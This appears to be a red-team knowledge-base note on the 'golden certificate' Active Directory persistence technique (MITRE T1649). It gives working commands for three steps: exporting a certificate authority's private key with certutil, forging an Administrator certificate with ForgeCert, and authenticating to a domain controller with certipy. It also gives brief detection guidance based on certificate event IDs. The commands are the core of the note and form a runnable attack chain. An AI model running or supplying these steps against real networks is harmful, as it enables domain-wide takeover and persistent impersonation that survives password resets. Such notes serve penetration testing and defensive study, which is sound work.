---
note_id: AD-6-02
title: "Golden certificate (CA key theft)"
type: technique
phase: persist
mitre: [T1649]
impact_tier: tier-0
state_modifying: false
tools: [forgecert, certipy]
canvas_node_id: 088edf3e0c28
tags: [active-directory, technique, phase/persist, mitre/T1649, tier-0]
---

# Golden certificate (CA key theft)

**MITRE:** `T1649`  |  **Phase:** `persist`  |  **Tools:** `forgecert`, `certipy`
> **Detection:** Certificate issuance that bypasses the normal CA request workflow.

---

### Affected object / attribute
**CA private key** (CA host compromise or backup).

### Concept (deep)
Forge certificates for any user → **PKINIT** → long-lived domain persistence (valid until the CA cert expires, independent of password resets).

### Commands
```bash
# ── Export CA key (on CA) ────────────────────────────────────────────
certutil -backupKey C:\backup

# ── Forge a certificate ─────────────────────────────────────────────
ForgeCert.exe --CaCertPath ca.pfx --CaCertPassword p \
  --Subject "CN=Administrator" \
  --SubjectAltName administrator@corp.local --NewCertPath admin.pfx

# ── Authenticate ─────────────────────────────────────────────────────
certipy auth -pfx admin.pfx -dc-ip 10.10.10.5
```

### Detection
**4886/4887** for certificates whose serial does not match CA issuance logs; CA key export audit.

---

## Connections
- **Parent MOC:** [[06 - Domain Persistence & Dominance]]
- **Upstream / Prerequisites:** [[AdminSDHolder - SDProp persistence]] *(CA access)*
- **Downstream / Next Steps:** [[M6 - Domain Dominance]] *(CA key theft)*
- **Related Concepts:** [[AD CS ESC12 (CA signing-key exposure)]], [[Golden ticket]]
- **Tools Used:** [[ForgeCert]], [[Certipy]]
- **Visual Map:** [[AD.canvas]]
